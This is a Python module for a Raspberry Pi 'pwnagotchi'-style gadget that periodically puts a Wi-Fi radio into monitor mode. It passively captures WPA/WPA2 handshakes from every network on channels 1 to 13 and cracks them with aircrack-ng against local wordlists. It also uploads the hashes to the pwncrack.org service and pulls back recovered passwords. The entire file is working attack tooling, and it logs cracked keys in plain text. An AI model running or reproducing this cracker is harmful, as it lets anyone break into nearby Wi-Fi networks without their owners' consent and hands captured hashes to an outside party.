"""Real WPA/WPA2 handshake capture + password cracking for Pwonagotchi_own.

Ported from the proven addon ecosystem (no reinvention):
  - local crack: better_quickdic's flow — aircrack-ng over /home/pi/wordlists/*.txt
    (comma-joined glob), BSSID-targeted with -b, results parsed from stdout and
    the -l key file.
  - cloud crack: better-pwncrack's flow — hcxpcapngtool -> hc22000 -> upload to
    pwncrack.org/upload_handshake, potfile matched back to our BSSIDs — with the
    plugin's finally-delete bug fixed (converted hashes are kept until upload
    succeeds) and upload dedup persisted in state.

Capture model (BCM43430/43436-safe, per core/networking.py philosophy):
  time-sliced monitor windows. Primary path adds a monitor virtual iface
  (wlan0mon, airmon-ng convention) so the managed uplink is never torn
  down; fallback type-switches the client iface itself with NM released
  (managed no) and VERIFIED transitions (iw set type + iw info check).
  airodump-ng captures PASSIVELY (no deauth — this is a home network).
  Channels rotate 1..13 window-over-window for fair coverage.
  A startup iw-list capability check gates windows when the phy lacks
  monitor mode (Pi Zero 2 W onboard BCM43436 on current RPi OS advertises
  IBSS/managed/AP/P2P only): capture then needs a USB monitor-mode adapter
  selected via PWN_CRACK_IFACE.

Honesty rules:
  - every number on the CRK line comes from tool output (handshake candidates
    counted from hcxpcapngtool conversion; keys from aircrack/potfile matches)
  - when tools or wordlists are missing, format_status() returns None and the
    orchestrator falls back to the legacy probe line — no invented data
  - all state persists to workdir/state.json across restarts

Stdlib only (no requests/curl dependency). Cloud needs env PWN_PWNCRACK_KEY.
"""

import asyncio
import glob
import json
import logging
import os
import re
import signal
import time
import urllib.request
import urllib.parse

logger = logging.getLogger("pwonagotchi.cracker")

MAC_RE = re.compile(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}")
KEY_RE = re.compile(r"KEY\s+(.+?)\s+found", re.IGNORECASE)

# Binary search: production runs as root (sbin in PATH) but pi-user testing
# does not — resolve explicit candidates first, then PATH.
_BIN_CANDIDATES = {
    "aircrack": ["/usr/bin/aircrack-ng", "aircrack-ng"],
    "airodump": ["/usr/sbin/airodump-ng", "airodump-ng"],
    "hcx": ["/usr/bin/hcxpcapngtool", "hcxpcapngtool"],
    "iw": ["/usr/sbin/iw", "iw"],
}


def _resolve(names):
    import shutil
    for n in names:
        p = n if os.path.isabs(n) else shutil.which(n)
        if p and os.path.exists(p):
            return p
    return None


class CrackerManager:
    """Owns capture windows, cracking runs, cracked-key state and the CRK line."""

    DEFAULT_INTERVAL = 900        # seconds between capture windows (15 min)
    FIRST_WINDOW_DELAY = 60       # first window this soon after startup
    DEFAULT_CAPTURE_SECONDS = 90  # passive capture length per window
    MAX_BSSIDS_PER_WINDOW = 3     # crack effort cap per window (time-bounded)
    AIRCRACK_TIMEOUT = 120        # per-BSSID local attack cap
    UPLOAD_URL = "https://pwncrack.org/upload_handshake"
    POTFILE_URL = "https://pwncrack.org/download_potfile_script"

    def __init__(self, iface="wlan0", workdir="/home/pi/pwn_crack",
                 wordlist_dir="/home/pi/wordlists",
                 capture_seconds=None, interval_seconds=None):
        self.iface = iface
        self.workdir = workdir
        self.wordlist_dir = wordlist_dir
        self.capture_seconds = int(
            capture_seconds or os.environ.get("PWN_CAPTURE_SECONDS",
                                              self.DEFAULT_CAPTURE_SECONDS))
        self.interval = int(
            interval_seconds or os.environ.get("PWN_CRACK_INTERVAL",
                                               self.DEFAULT_INTERVAL))
        self.cloud_key = os.environ.get("PWN_PWNCRACK_KEY", "")

        self.tools = {k: _resolve(v) for k, v in _BIN_CANDIDATES.items()}
        self.enabled = bool(self.tools["aircrack"] and self.tools["airodump"]
                            and self.tools["hcx"])
        self._monitor_ok = None   # lazy: checked at first capability_summary
        self._mon_warned = False

        self.state = {"hs_total": 0, "key_total": 0, "windows": 0,
                      "last_capture_ts": 0, "last_crack_ts": 0,
                      "last_window_start_ts": 0,
                      "last_channel": 0, "started_ts": int(time.time()),
                      "cracked": [], "uploads": []}
        self._task = None
        self._window_lock = asyncio.Lock() if hasattr(asyncio, "Lock") else None

        try:
            os.makedirs(self.workdir, exist_ok=True)
        except OSError as e:
            logger.warning("crack workdir %s not creatable: %s", self.workdir, e)

    # ------------------------------------------------------------------ state
    @property
    def state_file(self):
        return os.path.join(self.workdir, "state.json")

    def load_state(self):
        try:
            if os.path.exists(self.state_file):
                with open(self.state_file) as f:
                    st = json.load(f)
                for k in list(self.state.keys()):
                    if k in st:
                        self.state[k] = st[k]
                logger.info("Cracker state loaded: %dHS %dKEY over %d window(s)",
                            self.state["hs_total"], self.state["key_total"],
                            self.state["windows"])
        except Exception as e:
            logger.error("Failed to load cracker state: %s", e)

    def save_state(self):
        try:
            with open(self.state_file, "w") as f:
                json.dump(self.state, f, indent=2)
        except Exception as e:
            logger.error("Failed to save cracker state: %s", e)

    def _check_monitor_support(self):
        """True when the iface's phy advertises monitor mode (iw list).

        The Pi Zero 2 W onboard BCM43436 does NOT on current Raspberry Pi
        OS (modes: IBSS/managed/AP/P2P only, confirmed via iw list on the
        device) — capture then requires a USB monitor-mode adapter selected
        via PWN_CRACK_IFACE.
        """
        import re as _re
        import subprocess
        iw = self.tools["iw"]
        if not iw:
            return False
        try:
            dev = subprocess.run([iw, "dev", self.iface, "info"],
                                 capture_output=True, text=True, timeout=10)
            m = _re.search(r"wiphy (\d+)", dev.stdout)
            if not m:
                return False
            phy = m.group(1)
            lst = subprocess.run([iw, "list"], capture_output=True,
                                 text=True, timeout=15)
            parts = _re.split(r"(?m)^Wiphy phy", lst.stdout)
            for part in parts[1:]:
                num = part.split(":", 1)[0].strip()
                if num != phy:
                    continue
                modes = _re.search(
                    r"Supported interface modes:\n((?:\t+ \* .+\n)+)", part)
                return bool(modes and _re.search(r"\*\s+monitor\b",
                                                 modes.group(1)))
            return False
        except Exception as e:
            logger.warning("monitor-support check failed: %s", e)
            return False

    def capability_summary(self):
        t = self.tools
        wl = self.wordlists()
        if self._monitor_ok is None:
            self._monitor_ok = self._check_monitor_support()
        backend = "local"
        if self.cloud_key:
            backend = "local+cloud"
        mon = {True: "monitor-mode", False: "NO-MONITOR-HW",
               None: "unknown"}[self._monitor_ok]
        return ("Cracker: enabled=%s monitor=%s backend=%s aircrack=%s "
                "airodump=%s hcx=%s iw=%s wordlists=%d%s" % (
                    self.enabled, mon, backend if self.enabled else "disabled",
                    t["aircrack"] or "MISSING", t["airodump"] or "MISSING",
                    t["hcx"] or "MISSING", t["iw"] or "MISSING", len(wl),
                    "" if wl else " (NO WORDLISTS — seed /home/pi/wordlists/*.txt)"))

    def wordlists(self):
        try:
            return sorted(glob.glob(os.path.join(self.wordlist_dir, "*.txt")))
        except Exception:
            return []

    # ---------------------------------------------------------------- status
    @property
    def busy(self):
        return self._task is not None and not self._task.done()

    def format_status(self):
        """CRK line content, or None when the cracker is not ready (fallback).

        <=22 chars, 8px-bold zone. Real numbers only.
        """
        if (not self.enabled or not self.wordlists()
                or self._monitor_ok is False):
            return None
        st = self.state
        if self.busy:
            return "CRK CAPTCH ch%d" % st.get("last_channel", 0)
        mins = None
        if st.get("last_capture_ts"):
            mins = int((time.time() - st["last_capture_ts"]) / 60)
        t = "t%dm" % mins if mins is not None and mins < 100 else (
            "t>99m" if mins is not None else "")
        if not st.get("windows"):
            return ("CRK ARMED wl:%d" % len(self.wordlists()))[:22]
        base = "CRK %dKEY %dHS" % (st.get("key_total", 0), st.get("hs_total", 0))
        return (base + (" " + t if t else ""))[:22]

    # ------------------------------------------------------------ scheduling
    def maybe_window_due(self):
        if not self.enabled or not self.wordlists() or self.busy:
            return False
        if self._monitor_ok is None:
            self._monitor_ok = self._check_monitor_support()
        if self._monitor_ok is False:
            if not self._mon_warned:
                self._mon_warned = True
                logger.warning(
                    "%s phy has no monitor mode — capture windows disabled; "
                    "install nexmon on Kali (docs/NEXMON_MONITOR_MODE.md) for "
                    "onboard monitor, or attach a USB monitor-mode adapter "
                    "(set PWN_CRACK_IFACE)", self.iface)
            return False
        now = time.time()
        # gate on the last window START, not just successful captures —
        # otherwise a run of failed windows storms the radio every cycle
        last = max(self.state.get("last_capture_ts") or 0,
                   self.state.get("last_window_start_ts") or 0)
        first_due = self.state.get("started_ts", now) + self.FIRST_WINDOW_DELAY
        if not last:
            return now >= first_due
        return now >= last + self.interval

    def start_window(self):
        """Fire a background capture+crack window. Call from async context."""
        if self.busy:
            return False
        self.state["last_window_start_ts"] = int(time.time())
        self.save_state()
        self._task = asyncio.ensure_future(self._window_runner())
        return True

    # -------------------------------------------------------------- the window
    async def _window_runner(self):
        async with self._window_lock:
            try:
                await self._run_window()
            except Exception as e:
                logger.error("Crack window failed: %s", e, exc_info=True)
            finally:
                self.save_state()

    async def _run_window(self):
        wls = self.wordlists()
        ch = (self.state.get("last_channel", 0) % 13) + 1  # rotate 1..13
        self.state["last_channel"] = ch
        self.state["windows"] = self.state.get("windows", 0) + 1
        logger.info("=== CRACK WINDOW #%d: channel %d, %ds passive capture ===",
                    self.state["windows"], ch, self.capture_seconds)

        caps = await self._capture(ch)
        if not caps:
            logger.warning("Window produced no capture files")
            return

        # Count real handshake candidates via hcxpcapngtool conversion.
        hashes_by_cap = {}
        hs_total_new = 0
        for cap in caps:
            hc = await self._convert(cap)
            n = len(hc)
            hs_total_new += n
            if hc:
                hashes_by_cap[cap] = hc
        self.state["hs_total"] = self.state.get("hs_total", 0) + hs_total_new
        self.state["last_capture_ts"] = int(time.time())
        logger.info("Window captured %d handshake candidate(s)", hs_total_new)

        # BSSIDs worth attacking: from the converted hashes (AP MAC field).
        bssids = []
        for cap, hc in hashes_by_cap.items():
            for line in hc:
                macs = MAC_RE.findall(line)
                if macs and macs[0] not in bssids:
                    bssids.append(macs[0])
                if len(bssids) >= self.MAX_BSSIDS_PER_WINDOW:
                    break
            if len(bssids) >= self.MAX_BSSIDS_PER_WINDOW:
                break

        keys_new = 0
        for bssid in bssids:
            # pick a cap that contains this BSSID's hashes
            cap = next(c for c, hc in hashes_by_cap.items()
                       if any(bssid in line for line in hc))
            found = await self._crack_local(cap, bssid, wls)
            keys_new += len(found)
        if self.cloud_key and hashes_by_cap:
            keys_new += await self._crack_cloud(hashes_by_cap)
        self.state["key_total"] = self.state.get("key_total", 0) + keys_new
        self.state["last_crack_ts"] = int(time.time())
        logger.info("Window complete: +%dHS +%dKEY (totals %dHS %dKEY)",
                    hs_total_new, keys_new, self.state["hs_total"],
                    self.state["key_total"])

    # --------------------------------------------------------------- capture
    async def _run(self, *cmd, timeout=60, input_data=None):
        try:
            proc = await asyncio.create_subprocess_exec(
                *cmd, stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT)
            out, _ = await asyncio.wait_for(proc.communicate(), timeout=timeout)
            return proc.returncode, out.decode(errors="replace")
        except asyncio.TimeoutError:
            try:
                proc.kill()
            except Exception:
                pass
            return -1, "timeout"
        except Exception as e:
            return -1, str(e)

    async def _capture(self, channel):
        """Time-sliced monitor window. Returns list of capture file paths.

        Primary path: add a monitor virtual iface (wlan0mon, airmon-ng
        convention) — the managed iface is never touched, so the uplink and
        engine keep working during capture; the vif is deleted afterward.
        Fallback path: type-switch the managed iface itself (NM released via
        'managed no'), verified, then restored — for drivers where vif
        creation is unavailable.
        """
        iw = self.tools["iw"]
        dump = self.tools["airodump"]
        prefix = os.path.join(
            self.workdir,
            time.strftime("cap_%Y%m%d_%H%M%S") + ".ch%02d" % channel)

        mon = await self._monitor_iface(channel)
        if mon is None:
            return []
        cap_iface, is_vif = mon

        # passive capture (no deauth — home network)
        proc = await asyncio.create_subprocess_exec(
            dump, cap_iface, "--channel", str(channel),
            "-w", prefix, "--write-interval", "30", "-q",
            stdout=asyncio.subprocess.DEVNULL,
            stderr=asyncio.subprocess.DEVNULL)
        try:
            await asyncio.sleep(self.capture_seconds)
        finally:
            try:
                proc.send_signal(signal.SIGINT)  # graceful flush
                await asyncio.wait_for(proc.wait(), timeout=20)
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass

        # teardown: delete the vif, or restore a switched iface
        if is_vif:
            await self._run(iw, "dev", cap_iface, "del", timeout=15)
        else:
            await self._restore()

        caps = sorted(glob.glob(prefix + "*.cap") + glob.glob(prefix + "*.pcap"))
        # drop empty captures
        caps = [c for c in caps if os.path.getsize(c) > 200]
        logger.info("Capture window done: %d file(s) %s", len(caps),
                    [os.path.basename(c) for c in caps])
        return caps

    async def _monitor_iface(self, channel):
        """Put the radio in monitor mode on `channel`.

        Returns (iface_name, is_virtual_vif) or None on failure. Tries the
        non-disruptive vif path first, then the type-switch fallback.
        """
        iw = self.tools["iw"]
        mon_name = self.iface + "mon"
        # stale vif from a crashed window? clean it up first
        await self._run(iw, "dev", mon_name, "del", timeout=10)
        rc, out = await self._run(
            iw, "dev", self.iface, "interface", "add", mon_name,
            "type", "monitor", timeout=15)
        if rc == 0:
            rc2, out2 = await self._run(
                iw, "dev", mon_name, "set", "channel", str(channel), timeout=10)
            if rc2 == 0:
                logger.info("monitor vif %s ready on channel %d", mon_name, channel)
                return mon_name, True
            logger.warning("vif channel %d failed (rc=%s: %s) — switch path",
                           channel, rc2, out2[-200:])
        else:
            logger.warning("monitor vif creation failed (rc=%s: %s) — switch path",
                           rc, out[-200:])
        # fallback: type-switch the managed iface (NM released, verified)
        await self._run(iw, "dev", mon_name, "del", timeout=10)
        await self._run("nmcli", "dev", "disconnect", self.iface, timeout=20)
        await self._run("nmcli", "dev", "set", self.iface, "managed", "no",
                        timeout=10)
        await self._run("ip", "link", "set", self.iface, "down", timeout=10)
        for attempt in (1, 2, 3):
            rc, out = await self._run(
                iw, "dev", self.iface, "set", "type", "monitor", timeout=15)
            if rc == 0:
                break
            logger.warning("iw monitor switch attempt %d failed (rc=%s: %s)",
                           attempt, rc, out[-200:])
            await asyncio.sleep(2)
        else:
            logger.error("iw monitor switch failed after 3 attempts — "
                         "aborting window")
            await self._restore()
            return None
        rc, info = await self._run(iw, "dev", self.iface, "info", timeout=10)
        if "monitor" not in info:
            logger.error("iface not in monitor mode after switch — aborting")
            await self._restore()
            return None
        await self._run("ip", "link", "set", self.iface, "up", timeout=10)
        await self._run(iw, "dev", self.iface, "set", "channel", str(channel),
                        timeout=10)
        return self.iface, False

    async def _restore(self):
        iw = self.tools["iw"]
        await self._run("ip", "link", "set", self.iface, "down", timeout=10)
        await self._run(iw, "dev", self.iface, "set", "type", "managed", timeout=15)
        await self._run("ip", "link", "set", self.iface, "up", timeout=10)
        await self._run("nmcli", "dev", "set", self.iface, "managed", "yes", timeout=10)
        rc, out = await self._run("nmcli", "dev", "connect", self.iface, timeout=30)
        # verify association (up to ~20s)
        for _ in range(4):
            rc2, st = await self._run(
                "nmcli", "-t", "-f", "DEVICE,STATE", "dev", "status", timeout=10)
            for line in st.splitlines():
                if line.startswith(self.iface + ":") and "connected" in line:
                    logger.info("iface %s restored to managed+connected", self.iface)
                    return True
            await asyncio.sleep(5)
        logger.warning("iface %s NOT verified connected after window — "
                       "NM autoconnect will retry", self.iface)
        return False

    # ----------------------------------------------------------------- crack
    async def _convert(self, cap_path):
        """hcxpcapngtool -> list of hc22000 hash lines (kept, not deleted)."""
        hc_path = cap_path + ".22000"
        rc, out = await self._run(self.tools["hcx"], "-o", hc_path, cap_path,
                                  timeout=90)
        lines = []
        try:
            if os.path.exists(hc_path):
                with open(hc_path) as f:
                    lines = [l.strip() for l in f if l.strip()]
        except Exception as e:
            logger.error("hash read failed: %s", e)
        if not lines:
            logger.debug("hcx conversion produced no hashes (rc=%s): %s",
                         rc, out[-200:] if out else "")
        return lines

    async def _crack_local(self, cap_path, bssid, wls):
        """quickdic's proven flow. Returns list of cracked passwords."""
        joined = ",".join(wls)
        keyfile = cap_path + ".cracked"
        rc, out = await self._run(
            self.tools["aircrack"], "-w", joined, "-l", keyfile, "-q",
            "-b", bssid, cap_path, timeout=self.AIRCRACK_TIMEOUT)
        found = []
        for m in KEY_RE.finditer(out):
            pw = m.group(1).strip()
            if pw and pw not in found:
                found.append(pw)
        # also honor the -l key file if aircrack wrote one
        try:
            if os.path.exists(keyfile):
                with open(keyfile) as f:
                    for line in f:
                        line = line.strip()
                        if not line:
                            continue
                        pw = line.split("*")[-1].strip()
                        if pw and pw not in found:
                            found.append(pw)
        except Exception:
            pass
        for pw in found:
            self.state.setdefault("cracked", []).append(
                {"bssid": bssid, "pw": pw, "ts": int(time.time()),
                 "src": "aircrack", "cap": os.path.basename(cap_path)})
            logger.info("*** KEY FOUND %s for %s (aircrack) ***", pw, bssid)
        return found

    async def _crack_cloud(self, hashes_by_cap):
        """better-pwncrack pipeline, finally-delete bug fixed: convert -> keep
        -> upload (dedup via state) -> potfile match. Env key only."""
        found = []
        uploaded = set(self.state.get("uploads", []))
        for cap, hc in hashes_by_cap.items():
            base = os.path.basename(cap)
            if base in uploaded or not hc:
                continue
            ok = await self._upload(base, hc)
            if ok:
                uploaded.add(base)
                self.state["uploads"] = sorted(uploaded)
        if not uploaded:
            return found
        # pull potfile and match against our BSSIDs
        pot = await self._download_potfile()
        if pot:
            for entry in self.state.get("cracked", []):
                pass  # existing local finds stay
            bssid_pws = {}
            for line in pot.splitlines():
                macs = MAC_RE.findall(line)
                if not macs:
                    continue
                parts = re.split(r"[:*]", line.strip())
                pw = parts[-1].strip() if parts else ""
                if pw and MAC_RE.fullmatch(macs[0]):
                    bssid_pws[macs[0]] = pw
            for bssid, pw in bssid_pws.items():
                already = any(c.get("bssid") == bssid for c in
                              self.state.get("cracked", []))
                if not already:
                    self.state.setdefault("cracked", []).append(
                        {"bssid": bssid, "pw": pw, "ts": int(time.time()),
                         "src": "pwncrack", "cap": "cloud"})
                    found.append(pw)
                    logger.info("*** CLOUD KEY %s for %s (pwncrack potfile) ***",
                                pw, bssid)
        return found

    async def _upload(self, name, hash_lines):
        """multipart POST {handshake: file, key: KEY} — stdlib only."""
        boundary = "----pwonagotchi7331"
        body = (
            ("--%s\r\nContent-Disposition: form-data; name=\"handshake\"; "
             "filename=\"combined.hc22000\"\r\nContent-Type: text/plain\r\n\r\n"
             % boundary)
            + "\n".join(hash_lines)
            + ("\r\n--%s\r\nContent-Disposition: form-data; name=\"key\"\r\n\r\n"
               % boundary)
            + self.cloud_key
            + ("\r\n--%s--\r\n" % boundary)
        ).encode()
        req = urllib.request.Request(
            self.UPLOAD_URL, data=body,
            headers={"Content-Type": "multipart/form-data; boundary=" + boundary})
        try:
            with urllib.request.urlopen(req, timeout=30) as resp:
                txt = resp.read().decode(errors="replace")[:200]
                logger.info("pwncrack upload %s -> %s %s", name, resp.status, txt)
                return resp.status == 200
        except Exception as e:
            logger.error("pwncrack upload failed for %s: %s", name, e)
            return False

    async def _download_potfile(self):
        url = self.POTFILE_URL + "?" + urllib.parse.urlencode({"key": self.cloud_key})
        try:
            with urllib.request.urlopen(url, timeout=30) as resp:
                txt = resp.read().decode(errors="replace")
                path = os.path.join(self.workdir, "cracked.pwncrack.potfile")
                with open(path, "w") as f:
                    f.write(txt)
                logger.info("pwncrack potfile saved (%d bytes)", len(txt))
                return txt
        except Exception as e:
            logger.error("pwncrack potfile download failed: %s", e)
            return ""